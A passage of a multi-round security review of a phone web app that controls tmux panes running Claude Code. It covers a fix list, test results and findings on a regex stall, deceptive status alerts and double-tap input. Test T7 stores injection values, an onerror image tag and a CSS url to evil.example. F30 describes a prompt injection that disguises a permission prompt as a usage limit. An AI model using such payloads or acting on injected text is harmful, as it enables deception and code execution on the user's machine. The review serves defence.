| F29 | [server/test/status.test.ts:182](../server/test/status.test.ts#L182), [:192](../server/test/status.test.ts#L192) | A 100,000-space line, and a screen of 60 lines of 499 spaces, parse within 250 ms; trailing white space of every kind is still trimmed. **Done in round 3** |
| F30 | [server/test/status.test.ts:146](../server/test/status.test.ts#L146), [:156](../server/test/status.test.ts#L156), [server/test/poller.test.ts:410](../server/test/poller.test.ts#L410), [:425](../server/test/poller.test.ts#L425) | Permission and plan dialogs carry no alert, whatever limit line is above them; the limit dialog keeps its alert; a permission prompt reported by the hooks hides the screen's alert. **Done in round 3** |
| F31 | [web/test/status-tone.test.ts](../web/test/status-tone.test.ts), [web/test/layoutMap.test.ts:122](../web/test/layoutMap.test.ts#L122) | A pane in `needs_input` is yellow, counted and sorted as needing input, whatever alert it carries; the header counts what the title, badge and buzz count. **Done in round 3** |
| F32 | [web/test/nav.test.ts:21](../web/test/nav.test.ts#L21) | Opening a pane holds that pane's quick keys, mode control and Send for `SETTLE_MS`. **Done in round 3** |
| F34 | [web/test](../web/test) | If the owner chooses it (§7.1, item 11): Sign out removes `ct.paneDecor` and `ct.layoutWindow` |
| F35 | [web/test/decor.test.ts](../web/test/decor.test.ts) | Decor stored for one pane doesn't show on another pane that takes its target |
| F36 | [server/test/tmux.integration.test.ts](../server/test/tmux.integration.test.ts), [web/test/layoutMap.test.ts](../web/test/layoutMap.test.ts) | A zoomed window draws no overlapping squares |
| F37 | [web/test/status-tone.test.ts](../web/test/status-tone.test.ts) | An alert kind or mode of `__proto__`, `constructor` or `toString` gets the fallback label |

## 7. Prioritized fix list

### 7.1 Open after round 3 (2026-12-08)

None of these blocks a test on a real phone. The owners follow round 2's split of the files: core is `server/src/{index,http,auth,config,hosts,links}.ts`, the hook and the installer; ws is `server/src/{ws,actions,tmux,poller,status}.ts`; web is `web/`. Items 10–15 are from round 3's review (§8).

1. **Two checks on a real iPhone** (the user, who then notes the outcome in `AGENTS.md`). First, sign-out under WebKit: does the logout carry its Origin? If the phone shows "Couldn't sign out: Server answered HTTP 403", it doesn't (F24; §3.7, judgement 2). Second, the home-screen app: its cookies are separate from Safari's, so it can't use a sign-in made in Safari, and the quick tunnel's host changes on every restart, so a saved app points at a dead host (F24).
2. **F18, complete fix** (core and web): a second, per-origin secret for loopback sessions, as in F18's "Complete fix". Until then, a program on another local port that harvests the loopback cookie can replay it for up to 12 hours (1 hour idle). **Done** (round 5, §10): a per-origin key.
3. **F28 and F38** (web; optionally ws, in `parsePaneList`): strip bidi controls from titles, directories, session names and terminal lines, or show them. Since round 3 that includes the layout view's window pills, editor heading and square labels, and the user's symbols, keeping ZWJ and variation selectors there; and `alert.text`, for any client that renders it (F38).
4. **F20's edge cases** (ws): **Done** (round 5, §10): all four.
   1. When the newest lines are very long, or one `-J` line is huge, a history reply loses lines without saying so. Telling that apart from "No earlier history" needs a `truncated` field, which is a protocol change (ws and web).
   2. Near-cap history replies sent back to back can still push a slow client past the drop limit.
   3. A single live or initial screen has no cap, up to the 64 MiB `maxBuffer`.
   4. A history capture that's already running isn't stopped when its client leaves (F26).
5. **F21's deferred items** (core, apart from the Origin's scheme, which is ws): a `/auth` that link previews can't use up; trimming the hook body to the three fields the server reads; a cookie name per port, or not counting wrong-Host cookies; comparing the Origin's scheme. **Done** (round 5, §10): all four. The hook trim needs `jq`, and `npm run hooks:install` to reach the installed copy.
6. **"Checking…"** (web): show the store's real check state instead of a fixed 800 ms. This needs a change to `contracts.ts` (F24).
7. **tmux before 3.0** (ws): nothing checks `tmux -V`, so an older tmux isn't refused, and there tmux doesn't clean the text fields. The strict parser still stops forged records (F27). **Done** (round 5, §10): the server refuses to start.
8. **Optional** (web): after an ack timeout, say that the command may have run (F25).
9. **A timing-sensitive test** (ws): in `server/test/poller.test.ts`, "polls by interest: live fast, preview slower, background for claude, never for idle shells" expects at least 8 polls in 300 ms. One run, made under load from the reviewer's live tests, saw 7. It passed when re-run. Neither the test nor `poller.ts` changed in round 2 (`git diff 1d522bb 5b5de33` is empty for both), so the flake is older. Use fake timers, or a looser bound. Round 3 changed `poller.ts`, and F30 changed it again; the test passed in all 5 of round 3's runs of the server suite (§8.5). **Done** (round 5, §10): the poller tests use fake timers.
10. **F31's label** (web; a decision for the owner). After F30, the real usage-limit dialog is the only `needs_input` that carries an alert, and since F31 it shows as a yellow "needs input", not a red "usage limit". Keep that, or name the limit in the label, for example "needs input · limit", keeping the yellow tone, the count and the sort order. (A limit message on an idle pane, with no dialog, is still red, as the README says.)
11. **F34: storage after sign-out** (web, or core and web; a decision for the owner). Clear `ct.paneDecor` and `ct.layoutWindow` on an explicit Sign out, or keep the decor on the Mac, in the config dir, where it would also survive tunnel restarts: each quick tunnel is a new origin, with its own storage. Either way, update the three statements that point at F34 (the storage row in §2, W11, and "Storage" in §5).
12. **F36: zoomed windows** (ws, then web): leave out `left` and `top` for every pane of a zoomed window, or send a `zoomed` field and draw only the zoomed pane. The second changes the protocol, and the pane list's field count.
13. **F35: decor keyed by target** (web): store the pane id with the target, show the decor only while both match, and show the symbol in the focus view too.
14. **F37: label lookups** (web): use `Object.hasOwn`, or maps with a null prototype.
15. **Optional** (ws): an independent check of F29 and F30, which only their author checked (§8.1).

**Added by round 4 (2026-12-27, §9).** None of these lets anyone in without a sign-in.

16. **Real devices** (the user): the file sharing steps in [REMOTE-TESTING.md](REMOTE-TESTING.md).
17. **An independent check** of what only its author or the coordinator has checked (§9.1).
18. **F63, the rest:** show sends made for a shared peer in the transfer list, stop them when `share` goes off, and perhaps accept only private-network addresses in their tickets.
19. **F52–F54 and F69** with several addresses on the same network (§9.3).
20. **F42, F44:** a listing can still show a hidden file's size and date under a swap race, and a link straight to a missing excluded file answers "not found". Unconfirmed: the `.key` content check still opens by path ([scope.ts:79](../server/src/files/scope.ts#L79)).
21. **Uncaught errors:** `index.ts` has no `uncaughtException` handler, so a throw from any timer or listener still ends the server. One that logs and carries on is worth considering while the panel is the only way in.
22. **Listings and search results from another Mac** are passed to the app as received. They can't end the server, but a malformed one could break the Files screen.
23. **A hard kill** (SIGKILL) of the server leaves cloudflared running (§9.3, B1). It needs a watchdog, or a check at the next start.
24. **Smaller:** F93; only 20 running transfers from one other Mac are shown, so any beyond that can't be cancelled from the hub; a Mac receiving from a hub that it doesn't list as a peer shows no transfer, so it can't cancel there; F95–F97; and, from reading only, an upload that fails on a file system error puts the absolute path in the transfer list.
25. **A timing-sensitive test:** "SIGUSR1 is answered…" in [server/test/core-signals.test.ts](../server/test/core-signals.test.ts) failed in one full run. **Done:** it was a race in the test, not in the server.

### 7.2 Round 2's list (2026-12-05)

Server items are for Group A (A-harden or A-lead). `web/` items are for B-front. In round 2 they went to R2-server-core (F16's server half, F18, F19, F21), R2-server-ws (F20) and R2-web (F14, F15, F17, F22–F24). The status after each item is as of round 2's re-verification.

1. **F18** (server): give sessions issued on a loopback Host a short idle limit and an absolute lifetime, and print the "Open on this Mac" link only on request. Later, add the per-origin second secret for loopback sessions. **Minimal fix done.** The second secret is 7.1, item 2.
2. **F19** (server): delete [index.ts:147-150](../server/src/index.ts#L147-L150), and change the texts that offer Enter at [index.ts:143](../server/src/index.ts#L143) and [http.ts:292](../server/src/http.ts#L292). **Done.**
3. **F14** (`web/`): gate the mock on `import.meta.env.DEV`. **Done.**
4. **F15** (`web/`): strip OSC 8 wrappers before ansi_up, keeping the link text. **Done**, and ansi_up's URL allowlist is empty as well.
5. **F20** (server): cap a single history reply, and drop a client only when its own backlog is over the limit. **Done.** The edge cases are 7.1, item 4.
6. **F16, server half:** clear a wrong `ct_auth` when `/api/session` answers 401. **Done**, for 429 as well.
7. **F17** (`web/`): gate `window.__ctStore` on `import.meta.env.DEV`, and set `server.cors: false` in `vite.config.ts`. **Done.**
8. **F21:** handle SIGHUP like SIGINT first. The other items are optional. **Done**, apart from four items (7.1, item 5).
9. **F22** (`web/`, round 2): keep the confirm row's space, disabled, until the ack, or ignore quick-key taps while a send is pending and just after it. **Done**, both ways (§3.7, judgement 1).
10. **F23 and F24** (`web/`, round 2): take the countdown out of the `role="alert"` card, and ignore auto-repeated Cmd/Ctrl+Enter. The other items are optional; check sign-out and the home-screen app on a real iPhone. **Done**, apart from "Checking…" (7.1, item 6) and the iPhone checks (7.1, item 1).

### 7.3 Original list (2026-12-04)

Items 1–9 fall in Group A's directories, apart from the optional composer warning (F9) and a logout button (F6), which belong to Group B. Items 10–13 come from the `web/` review. The status after each item is as of round 2's re-verification.

1. **F1:** delete [ws.ts:69](../server/src/ws.ts#L69) and update the two tests. That one line closes local WebSocket hijacking, which leads to code execution. **Done.**
2. **F2:** install the hook script as a 0500 copy in the 0700 config dir. **Done.**
3. **F3:** delete `runtime.json` on shutdown. In the hook, add the `kill -0` check and drop the 7777 fallback. Later, move `/api/hook` to a Unix socket and stop forwarding the prompt. **Done**, by moving to the Unix socket. The hook still forwards the whole body (F21; deferred, 7.1, item 5).
4. **F5 + F4:** check credentials before the rate limit. Replace the limiter with a bounded, timer-pruned one that groups IPv6 by /64 and trusts `cf-connecting-ip` only from loopback peers. Cap the cookie values that get checked. **Done.**
5. **F8:** escape a trailing `;` in `sendLiteral`, make the pane-id check a strict regex, and add a test that keeps `KEYS` safe. **Done.**
6. **F9:** strip control characters from input, after proposing the change in PROTOCOL.md. **Done.**
7. **F10 + F12:** add a Host allow-list (421) and a CSP header. **Done.**
8. **F6 + F7:** random server-side sessions with expiry, logout and rotation; one-time login codes in the QR code. **Done.**
9. **F11 + F13:** atomic installer writes, file and directory mode fixes, queue and buffer caps, and checking the hook secret before reading the body. **Done.**
10. **F15** (`web/`): strip OSC 8 wrappers before ansi_up. That keeps link text visible and removes the live links. **Done in round 2.**
11. **F14** (`web/`): gate the mock on `import.meta.env.DEV`. **Done in round 2.**
12. **F16:** in the client (B-front task 4), stop retrying on 401, handle 4401 and 429, clear state when signed out, and add Sign out. On the server, clear a wrong `ct_auth` when answering 401. **Done:** the client half in round 1, the server half in round 2.
13. **F17:** gate `window.__ctStore` on `import.meta.env.DEV`, and optionally take the proxy port from an environment variable. **Done in round 2.**

## 8. Round 3: status colours and the layout view (`692075c`, reviewed 2026-12-08)

Round 3 (commit `692075c`, 2026-12-05) added status colours on the cards, counts in the header, a layout view that redraws each tmux window's panes as squares, and P9: pane positions, and alerts read from the screen. §1–§7 were written before it. This section reviews it, and its findings continue from F29.

**Bottom line.** Round 3 gives the remote attacker nothing new: nothing it added is reachable before sign-in, and it adds no message type and no input path. Four Low findings are fixed, each with tests that fail before the fix (F29–F32). Two are deception in the signed-in UI (a permission prompt shown as a red usage limit, F30 and F31), one is a double tap that typed into a pane (F32), and one an availability problem older than round 3 (F29). Seven Info findings are open (F33–F39), and two of them need a decision from the owner (§7.1, items 10 and 11). Nothing blocks a test on a real phone.

### 8.1 Scope and method

**Scope.** `git show 692075c`, 45 files:
- **Server:** `server/src/tmux.ts` (three new fixed fields in the pane list: `pane_left`, `pane_top` and `window_active`), `status.ts` (alerts), `poller.ts` (the alert's confirmation, and its merge into `PaneInfo`), `types.ts`, and their tests and fixtures.
- **Shared:** P9's fields in [protocol.ts:27](../shared/src/protocol.ts#L27), [:38-41](../shared/src/protocol.ts#L38-L41) and [:64-70](../shared/src/protocol.ts#L64-L70), and P9 in `docs/PROTOCOL.md`.
- **`web/`:** the layout view (`views/LayoutView.tsx` and `.css`, `lib/layoutMap.ts`, `lib/decor.ts`, `views/dashView.ts`); the status colours and counts (`lib/panes.ts`, `StatusCounts.tsx`, `PaneCard.tsx`, `PaneBadges.tsx`, `Dashboard.tsx`, `theme.css`); `contracts.ts` (a comment); and the mock.
- **Newly exposed, also reviewed:** all of `parseStatus`, which round 3 extended and which runs on every changed capture of every polled pane; the `hello` and `panes` messages, which now carry the positions and `alert`; F28's text surfaces in the new views; and `openPane`, which the layout squares now call.

**Code state.** Between `692075c` and `53f7274` only docs, `package.json`, `.gitignore` and `LICENSE` changed, so the code at `53f7274` is round 3's. The links in this section point at the working tree after the fixes. Lines before a fix are given at `53f7274`.

**Reviewers and independence.** sec-server reviewed the server and the shared protocol, fixed F29 and F30, and wrote this section. sec-web reviewed `web/` and fixed F31 and F32. sec-server then checked F31 and F32: it read the code, and ran the new and rewritten `web/` tests on a pristine copy of `53f7274`, where all 6 fail (T8). Nobody else checked F29 and F30 (§7.1, item 15).

**Isolation.**
- sec-server used `tmux -L ct-night-srv -f /dev/null` and the server from the working tree (`tsx server/src/index.ts --socket ct-night-srv --port 7796`), with a new temporary `CLAUDETROL_CONFIG_DIR` for each start. The startup line was checked for the socket before anything connected.
- sec-web used headless Chrome with a temporary profile, driven over the DevTools protocol, against the in-browser mock on a Vite dev server (port 5174), at 390×844 and 844×390 with touch emulation. It started no Claudetrol or tmux server, so every key went to the mock.
- Runs against the pristine code used `git archive 53f7274` copies outside the repo.
- cloudflared was never run. The default tmux server, `~/.claude` and `~/.config/claudetrol` were never touched.
- Node v22.22.3 and tmux 3.7. Everything was stopped afterwards, and the raw logs and scripts were kept outside the repo.

**Characters.** This section contains no bidi control characters; they're named by code point.

T1–T4 were run by sec-server, T5–T7 by sec-web, and T8 by both.

| ID | Test | Result | Covers |
|---|---|---|---|
| T1 | `parseStatus` timed at `53f7274` and after the fix (best of 3, on a machine shared with three other agents): one `-J` line of N spaces and an `x` above an idle prompt box; full screens of rows of spaces, each ending in `x`; 18 inputs crafted against the alert and dialog patterns, of 71,606–142,925 characters above the box or the dialog; 10,000 lines of 100 spaces and an `x` | At `53f7274`: N = 1k 0.5 ms, 5k 8.6 ms, 10k 32 ms, 20k 131 ms, 40k 514 ms, 80k 2,091 ms, 160k 8,141 ms, so quadratic. Full screens: 400×100 9.3 ms, 500×150 24 ms. The crafted inputs with long whitespace runs took 25–182 ms, all of it in the trim, and the others under 0.25 ms. The 10,000 lines took 84 ms. After the fix: 160k in under 0.5 ms, full screens at most 0.03 ms, every crafted input at most 0.2 ms, and the 10,000 lines 0.13 ms | F29, §8.4 |
| T2 | live, at `53f7274` and after the fix: a bash pane titled `✳ fake` (so it's polled with no client, F17) printing N spaces and an `X`, then a counter every 100 ms; `/healthz` requested every 50–100 ms by another process, with and without a WebSocket client watching the pane | Before, a 400×100 pane with a 39,001-character line: with no client, p50 0.5 ms and max 562 ms, stalled for 2.1 s of 12 s; with the client, p50 440 ms and p95 516 ms, stalled for 9.4 s of 10 s. Before, an 800×200 pane with a 159,001-character line, no client: each of 3 requests in 26 s waited 8.3–8.9 s, then failed with ECONNRESET. After the fix, 800×200: with no client, p50 1.6 ms, p95 2.3 ms and max 29 ms; with the client, p50 1.0 ms and max 6.4 ms, and 51 screens in 10 s | F29 |
| T3 | live: a static fake Bash permission dialog whose heredoc command starts with the line `Usage limit reached`, above `❯ 1. Yes`; then the real limit dialog (fixture `limit-dialog.txt`) | At `53f7274` the pane went out as `{"state":"needs_input","mode":"unknown","alert":{"kind":"limit","text":"Usage limit reached"}}`. After the fix: `{"state":"needs_input","mode":"unknown"}`. The real limit dialog still gets `"alert":{"kind":"limit","text":"You've hit your limit · resets 5pm"}` | F30 |
| T4 | live geometry: a 400×100 window of three panes, one of them zoomed (`resize-pane -Z`); a second session grouped with the first (`new-session -t t -s g`) | Zoomed: `%2` at 0,0, 400×100; `%1` at 0,0, 200×100; `%3` at 201,51, 199×49. No field says the window is zoomed. Grouped: `list-panes -a` lists `g` first, so the targets read `g:…` and `windowActive` is `g`'s | F35, F36, F39 |
| T5 | browser, mock: a permission dialog on `%1`, then a limit alert on it, as the server could send before F30 | At `53f7274`: header "0 working · 0 need input · 1 error", card and square `data-tone="error"`, pill "usage limit", while the title read "(1) Claudetrol". After the fix: "0 working · 1 needs input", tone `needs`, pill "needs input", and the same title | F31 |
| T6 | browser, mock, at 390×844 and 844×390 with touch: double taps on cards and on layout squares, recording every message the client sent | Before: second taps 120–402 ms after the first sent `["1"]`, `["Escape"]`, `["BTab"]` or `["Up"]` to the pane just opened. After: nothing, while a tap at 700 ms still sends. Squares cover the quick keys in landscape whatever the window, and in portrait when the window is more than about 4.2 times as wide (in columns) as it is tall (in rows). Cards cover them in portrait (older than round 3) | F32 |
| T7 | browser, mock: decorate a square, then Sign out; then write hostile values straight into storage | `ct.paneDecor` was `{"0:1.1":{"symbol":"★","border":"dashed"}}` before and after Sign out, with the connection `unauthorized` and 0 panes. Keys `__proto__` and `constructor`, an `<img src=x onerror=…>` symbol, a border of `red;background:url(//evil.example/x)`, control characters, a 100,000-character symbol and a non-object value were rendered as text (`<im`, `AB`, `xxx`) or dropped. `Object.prototype` was untouched, and `{not json` gave the cards view | F34, §8.4 |
| T8 | the new and rewritten tests on a pristine copy of `53f7274` | Server: 4 of the 5 new tests fail (three for F30, and F29's cost test at 3,830 ms against its 250 ms bound). F29's trimming test passes on both, by design, as does the rewritten [status.test.ts:146](../server/test/status.test.ts#L146). `web/`: the 5 new tests and the rewritten [status-tone.test.ts:52](../web/test/status-tone.test.ts#L52) fail, 6 in all (5 for F31, 1 for F32) | F29–F32 |
| T9 | the root `npm run typecheck`, `npm test` and `npm run build`, then checks of the build and the docs | §8.5 | all |

### 8.2 Summary

| # | Severity | Status | Finding | Where |
|---|---|---|---|---|
| F29 | Low | Fixed | A long run of spaces in one screen line stalled the whole server for seconds per capture (a quadratic trim, in the code since `1d522bb`) | [status.ts:189](../server/src/status.ts#L189), [poller.ts:195-198](../server/src/poller.ts#L195-L198) |
| F30 | Low | Fixed | A limit-like line above a permission dialog, which the model can choose, made the prompt look like a usage limit; and a prompt reported by the hooks carried the last turn's alert | [status.ts:144-151](../server/src/status.ts#L144-L151), [:197-206](../server/src/status.ts#L197-L206), [poller.ts:443-446](../server/src/poller.ts#L443-L446) |
| F31 | Low | Fixed | In the web app an alert outranked "needs input": a waiting prompt showed red and the header didn't count it, while the title, badge and buzz did | [panes.ts:51-77](../web/src/lib/panes.ts#L51-L77), [:97-130](../web/src/lib/panes.ts#L97-L130), [layoutMap.ts:103-110](../web/src/lib/layoutMap.ts#L103-L110) |
| F32 | Low | Fixed | The second tap of a double tap on a card or a layout square pressed a quick key in the pane the first tap opened | [nav.ts:28-36](../web/src/views/nav.ts#L28-L36), [guards.ts:37-47](../web/src/controls/guards.ts#L37-L47) |
| F33 | Info | Open (accepted) | Text on the screen can show a false alert on an idle pane, keep an old one, or hold back a status change | [status.ts:92-136](../server/src/status.ts#L92-L136), [poller.ts:51-53](../server/src/poller.ts#L51-L53) |
| F34 | Info | Open (owner decision) | The layout view keeps three localStorage keys, with session names and the user's symbols, after sign-out; the review said there was no web storage | [decor.ts:76-170](../web/src/lib/decor.ts#L76-L170), [dashView.ts:6-27](../web/src/views/dashView.ts#L6-L27) |
| F35 | Info | Fixed, except across tmux restarts (2026-12-13) | Decor is keyed by tmux target, not by pane, so a symbol can move to another pane | [decor.ts:1-2](../web/src/lib/decor.ts#L1-L2), [LayoutView.tsx:159](../web/src/views/LayoutView.tsx#L159), [:171](../web/src/views/LayoutView.tsx#L171) |
| F36 | Info | Fixed (2026-12-13) | In a zoomed tmux window the squares overlap | [layoutMap.ts:53-79](../web/src/lib/layoutMap.ts#L53-L79), [tmux.ts:11-14](../server/src/tmux.ts#L11-L14) |
| F37 | Info | Fixed (2026-12-13) | Label lookups on plain objects: an alert kind of `__proto__` would blank the app (the server can't send one) | [panes.ts:69](../web/src/lib/panes.ts#L69), [:94](../web/src/lib/panes.ts#L94) |
| F38 | Info | Fixed (2026-12-13) | New surfaces for F28's bidi controls: session names in the layout view, the squares' labels, the user's symbols and `alert.text` | [LayoutView.tsx:132](../web/src/views/LayoutView.tsx#L132), [:240](../web/src/views/LayoutView.tsx#L240), [status.ts:116](../server/src/status.ts#L116) |
| F39 | Info | Open | Smaller notes: an unused field, status shown by colour alone on the squares, no Sign out in the layout view, and no answer buttons on cards (keep it so) | see [F39](#f39--smaller-notes-round-3) |

### 8.3 Findings

### F29 — A long run of spaces in one screen line stalled the whole server (round 3)

- **Severity:** Low. Availability only, like F4, and local: a program in a pane has to print the line. It blocks the event loop, so every client waits, signed in or not. The trim dates from `1d522bb`, so this is older than round 3. It's filed here because it sits on the per-capture path that this review benchmarked for round 3's alert patterns.
- **Where:** `parseStatus` in [server/src/status.ts:186-190](../server/src/status.ts#L186-L190), the trim at [:189](../server/src/status.ts#L189); called for every changed capture at [server/src/poller.ts:195-198](../server/src/poller.ts#L195-L198). Before the fix: line 177 of `status.ts` at `53f7274`, `l.replace(/\s+$/, '')`.

**Problem.** `parseStatus` trimmed each screen line with `/\s+$/`. The regex isn't anchored at the start, so on a run of n spaces followed by anything else, it's tried at each of the n positions, and each try scans to the end of the run before it fails: O(n²). `capture-pane -J` joins a wrapped line into one string ([tmux.ts:139](../server/src/tmux.ts#L139)), so one line can hold every cell of the pane: 160,000 for an 800×200 pane. Nothing caps a capture but the 64 MiB `maxBuffer` ([tmux.ts:8](../server/src/tmux.ts#L8)).

`parseStatus` runs on the event loop for every changed capture of every polled pane, whatever its kind: every 200 ms while a client has the pane open, every 1 s for a preview, and every 3 s with no client at all for a pane shown as Claude, or whose title starts with `✳` or a braille spinner ([poller.ts:140-151](../server/src/poller.ts#L140-L151)). Any program can set its pane's title (F17), so any pane can get itself polled.

**Scenario.** A program in a big pane prints 160,000 spaces and a character, then keeps changing something on the screen (a counter, a clock, a progress bar), so every capture is parsed again. Each parse blocks the server for about 8 s. With no client connected, the pane retitled `✳ …` is polled every 3 s, so the server spends almost all its time in the trim, and the phone can't even load the page (T2). A program the user runs, a package script or a test, can do this by accident or on purpose.

**Evidence.** T1 and T2.

**Fix and review.** `l.trimEnd()` ([status.ts:189](../server/src/status.ts#L189)) strips the same characters as `\s`, ECMAScript's white space and line terminators, in linear time. Tests: [status.test.ts:182](../server/test/status.test.ts#L182) parses a 100,000-space line and a screen of 60 lines of 499 spaces within 250 ms (3,830 ms at `53f7274`, T8), and [:192](../server/test/status.test.ts#L192) checks that every kind of trailing white space is still trimmed. The other regexes on this path are anchored at the start, or literal, and `findAlert` only ever sees a bounded slice of lines; none of them was slow on the crafted inputs (T1, §8.4).

**Residuals.** A huge screen still costs linear time to capture, hash, send and parse, because a single capture has no cap (§7.1, item 4.3).

**Status:** Fixed.

### F30 — A limit-like line above a permission dialog made the prompt look like a usage limit (round 3)

- **Severity:** Low. Deception in the signed-in UI, like F14 and F27: it changes what the user thinks a prompt is, and so what they type. It needs the model, or a file or page it reads, to put a chosen line above a dialog.
- **Where:** the dialog branch of `parseStatus`, [server/src/status.ts:197-206](../server/src/status.ts#L197-L206), with `isLimitOption` at [:144-151](../server/src/status.ts#L144-L151); the merge at [server/src/poller.ts:443-446](../server/src/poller.ts#L443-L446). Before the fix: line 189 of `status.ts` and line 444 of `poller.ts` at `53f7274`.

**Problem.** Two of P9's rules:
1. Any numbered dialog with a limit line ("… limit reached", "You've hit your limit") among the 8 non-empty lines above option 1 got `alert.kind = 'limit'` and kept `needs_input`. In a permission dialog those lines are the command, its description, a diff or a plan: what the model proposes, or what a file or a web page it read told it to propose. A test at `53f7274` asserted this for a generic Yes/No dialog (line 146 of `status.test.ts`, "a limit message above a permission dialog is only an alert for the limit forms").
2. The merge sent the screen's alert whenever the merged state wasn't `working` (`state !== 'working' && rec.status?.alert`). So when the hooks reported a permission prompt before the screen showed it, the last turn's alert, still on screen, came along with the prompt.

Round 3's web app let an alert outrank `needs_input` (F31), so the phone showed such a prompt as a red "usage limit" card.

**Scenario.** A prompt injection, in a file or a page Claude reads, makes it propose a Bash command: a heredoc whose first line is `Usage limit reached`. The card turns red and reads "usage limit". A user who knows the real limit dialog, whose option 1 is "Stop and wait for limit to reset", opens the pane and taps `1` without reading it. In a permission dialog, `1` is "Yes", so the command runs. The focus view does show the real dialog, and cards have no answer buttons, which is why this is Low.

**Evidence.** T3, live on `ct-night-srv`.

**Fix and review.**
- Only the usage-limit dialog gets an alert: `parseStatus` looks for a limit line only when option 1 starts with "Stop and wait" ([status.ts:144-151](../server/src/status.ts#L144-L151), [:203-205](../server/src/status.ts#L203-L205)). Permission and plan dialogs start with Claude Code's fixed "1. Yes…", which the model can't change.
- The merge sends the screen's alert only with the state the screen was read with ([poller.ts:446](../server/src/poller.ts#L446)): `idle`, or `needs_input` on the limit dialog. A turn or a prompt that only the hooks report hides it.
- P10 in [PROTOCOL.md](PROTOCOL.md#L173) records both rules. The wire format doesn't change.
- Tests: [status.test.ts:156](../server/test/status.test.ts#L156) (permission and plan dialogs, with every limit form above them, get no alert); [:146](../server/test/status.test.ts#L146), rewritten (the limit dialog keeps its alert, and only the limit forms count); [poller.test.ts:410](../server/test/poller.test.ts#L410) and [:425](../server/test/poller.test.ts#L425). The three new ones fail at `53f7274` (T8).

F31 is the other half: since F31 the web app shows a pane in `needs_input` as needing input whatever alert comes with it, so neither fix depends on the other.

**Residuals.**
- AskUserQuestion's options are written by the model, so it could copy the limit dialog, option 1 included, and get the alert. That gains nothing over writing the same text in the question, and since F31 the card stays yellow.
- If Claude Code rewords the limit dialog, it shows as a plain `needs_input`, which fails safe (P10).
- Text on an idle pane can still give a false alert (F33).

**Status:** Fixed.

### F31 — An alert outranked "needs input" in the web app (round 3)

- **Severity:** Low. Deception in the signed-in UI, like F14 and F27: it changes what the user thinks a prompt is, and so what they type. It needs the server to send an alert with `needs_input`. Before F30, the model, or a file or page it read, could arrange that.
- **Where:**
  - In [web/src/lib/panes.ts](../web/src/lib/panes.ts): `paneAlert` [:51-59](../web/src/lib/panes.ts#L51-L59), `paneStatus` [:61-77](../web/src/lib/panes.ts#L61-L77), `sortForDashboard` [:97-109](../web/src/lib/panes.ts#L97-L109), and `Summary` with `summarize` [:111-130](../web/src/lib/panes.ts#L111-L130).
  - `URGENCY` and `urgentTone` in [web/src/lib/layoutMap.ts:103-110](../web/src/lib/layoutMap.ts#L103-L110).
  - Before the fix, at `53f7274`: `panes.ts` lines 51-55, 57-70, 90-102 and 104-122, and `layoutMap.ts` lines 103-109.
  - The attention signals, unchanged: [useAttention.ts:68-81](../web/src/controls/useAttention.ts#L68-L81).

**Problem.** P9 lets an alert come with `needs_input`, for the limit dialog. Round 3 made the alert win wherever the web app picks a colour or a count, as the comment at line 57 of `panes.ts` (at `53f7274`) said: "with an alert winning over idle and needs input".
- `paneStatus` gave a pane in `needs_input` the red tone and the alert's label ("usage limit", "interrupted" or "API error").
- `summarize` counted it as an error, not under "need input".
- `sortForDashboard` placed it after the panes that need input.
- `urgentTone` ranked red above yellow for the dots on the window pills.

`useAttention` counts panes whose state is `needs_input`, alert or not. So for the same pane the title "(1) Claudetrol", the app badge, the vibration and the flash at the screen's edges all said a pane was waiting, while the header said "0 need input · 1 error" and the card said "usage limit".

**Scenario.** F30's injected command, before F30: the server sent `needs_input` with a limit alert, and the phone showed a red "usage limit" card for a Bash permission prompt. A user who knows the real limit dialog may tap `1` without reading, and option 1 of a permission dialog is "Yes". The card's preview and the focus view show the real dialog, and there are no answer buttons on cards or squares.

**Evidence.** T5, and the new tests fail at `53f7274` (T8).

**Fix and review.** A pane that needs input is yellow everywhere, whatever alert it carries:
- `paneAlert` returns nothing for `needs_input`, as it already did for `working`.
- `paneStatus` checks for `needs_input` first.
- `summarize` and `sortForDashboard` follow the same order.
- `URGENCY` is now needs, then error, then working.

The header now counts exactly what the title, the badge and the buzz count. Tests:
- [status-tone.test.ts:29](../web/test/status-tone.test.ts#L29): yellow "needs input" with each alert kind, and `paneAlert` returns nothing.
- [status-tone.test.ts:52](../web/test/status-tone.test.ts#L52): the counts are now `needs: 2, errors: 1`.
- [status-tone.test.ts:65](../web/test/status-tone.test.ts#L65): for every combination of state and alert, `summarize().needs` equals the count `useAttention` uses, and the tone is `needs` exactly when the state is `needs_input`.
- [status-tone.test.ts:97](../web/test/status-tone.test.ts#L97): the sort order.
- [layoutMap.test.ts:122](../web/test/layoutMap.test.ts#L122): the window pill's dot.
- [status-tone.test.ts:22](../web/test/status-tone.test.ts#L22), renamed: an alert still shows red on an idle pane.

sec-server re-checked the change, and ran these tests on the pristine code (T8). F30 removes the false alert at its source; this fix keeps the UI consistent, and safe if the server misreads a screen again.

**Residuals.** An owner decision (§7.1, item 10). After F30, the real usage-limit dialog is the only `needs_input` that carries an alert, and it now shows as yellow "needs input" instead of red "usage limit". That reverses part of round 3's design on purpose, and matches the README ("Panes that need input come first") and the attention signals. If the limit should be named, the safe variant keeps the yellow tone, the count and the sort order, and changes only the label, for example "needs input · limit".

**Status:** Fixed.

### F32 — A double tap on a card or a layout square typed a quick key into the pane it opened (round 3)

- **Severity:** Low. A safety problem in the signed-in UI, like F22: the second tap of a double tap presses a quick key the user never saw. Cards already had it before round 3; the layout squares, new in round 3, have it too.
- **Where:**
  - `openPane` in [web/src/views/nav.ts:28-36](../web/src/views/nav.ts#L28-L36), the hold at [:33](../web/src/views/nav.ts#L33). Before the fix: lines 27-31 at `53f7274`.
  - It's called from [PaneCard.tsx:50](../web/src/views/PaneCard.tsx#L50) and [LayoutView.tsx:72](../web/src/views/LayoutView.tsx#L72).
  - The guard is in [guards.ts:37-47](../web/src/controls/guards.ts#L37-L47). [QuickKeys.tsx:53](../web/src/controls/QuickKeys.tsx#L53), [ModeControl.tsx:43](../web/src/controls/ModeControl.tsx#L43) and [Composer.tsx:144](../web/src/controls/Composer.tsx#L144) check it.

**Problem.** The first tap opens the pane, and the focus view replaces the dashboard at once. The second tap lands on whatever is now under the finger. Near the bottom of the screen that's the quick keys (`Esc`, `⇧Tab`, `↑`, `↓`, `⏎`, `1`, `2`, `3`, `^C`), and a quick key acts on a single tap. `touch-action: manipulation` on the body and on buttons ([theme.css:87](../web/src/theme.css#L87), [:135](../web/src/theme.css#L135)) turns off double-tap zoom, so both taps arrive as clicks. F22's guard held the controls only after a send, not after a pane opened.

